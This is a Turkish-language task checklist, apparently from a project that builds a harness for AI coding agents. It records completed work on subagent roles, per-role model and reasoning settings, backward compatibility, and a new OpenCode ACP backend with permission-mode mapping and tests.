- [x] **S3 — `custom` ajan.** Ajan herhangi bir uygun backend'den herhangi bir modeli ve reasoning seviyesini kendisi seçer (bugünkü serbest `backend`/`model`/`reasoning` davranışı). Geçersiz model/reasoning hata verir; seçim gerekçesi (kısa) sonuç kaydına yazılır. — ✅ tamamlandı (2026-11-27)
- [x] **S4 — Ayarlar.** `settings` içinde rol → (backend → model, reasoning) tablosu; `/settings` ve TUI'den görüntüleme/düzenleme. Reasoning için `medium`/`high` gibi rol başına varsayılan seviye. — ✅ tamamlandı (2026-11-27)
- [x] **S5 — Tool şeması ve dokümantasyon.** `subagent` tool açıklaması rolleri ve ne zaman hangisinin kullanılacağını anlatsın (coder: kod yazma/düzeltme; designer: mimari, UI/UX, tasarım kararları; fast: kısa arama, özetleme, mekanik işler; custom: özel ihtiyaç). Açıklama metni sabit kalsın (prompt cache dostu, bkz. C1/C2). — ✅ tamamlandı (2026-11-27)
- [x] **S6 — Geriye uyumluluk.** Rol verilmeden `backend`/`model`/`reasoning` ile yapılan eski çağrılar `custom` gibi çalışmaya devam etsin. Fleet `prompt` ve advisor politikası da rol kabul etsin. — ✅ tamamlandı (2026-11-27)
- [x] **S7 — Görünürlük ve test.** TUI/REPL'de subagent listesinde rol etiketi (`coder/claude:sonnet-high` gibi); history kaydında rol alanı; rol → model çözümleme ve fallback için birim testleri. — ✅ tamamlandı (2026-11-27)

---

## Yeni Backend: OpenCode ACP (2026-11-28)

- [x] **O1 — `opencode` backend'i ekle.** Mini-harness'a yeni bir ACP backend'i olarak OpenCode eklenecek: `--backend opencode` `opencode acp` sürecini stdio üzerinden spawn eder. Gerekenler: `initialize`/`session/new`/`session/prompt`/`session/update` eşlemesi, model seçimi (OpenCode provider/model id'leri), reasoning seviyesi eşlemesi, izin modlarının (`auto-read`, `plan`, `ask`, `auto-all`) OpenCode izin ayarlarına çevrilmesi, usage/ctx telemetrisinin toplanması (C1 ile aynı yol), `session/load` desteğinin algılanması (yoksa replay), cwd parametresi ve TUI/REPL backend seçicisine eklenmesi. `agy`/`claude` backend'lerindeki hata/yeniden başlatma davranışı birebir; mock backend ile birim testleri + gerçek `opencode acp` ile smoke test. — ✅ tamamlandı (2026-11-28): `--backend opencode` (`opencode acp`, `OPENCODE_ACP_CMD` override) eklendi; model/reasoning → `configOptions` (`effort`) eşlemesi, `plan`/`build` mode eşlemesi, native `session/load` resume, usage generic yoldan; canlı smoke testler + mock birim testler geçti. Not: `ask`/`auto-all` native karşılığı yok (build/plan + prompt-directive); `/role` komutu settings tarafında hâlâ agy|claude ile sınırlı (roles.rs fallback'i opencode'u destekliyor).
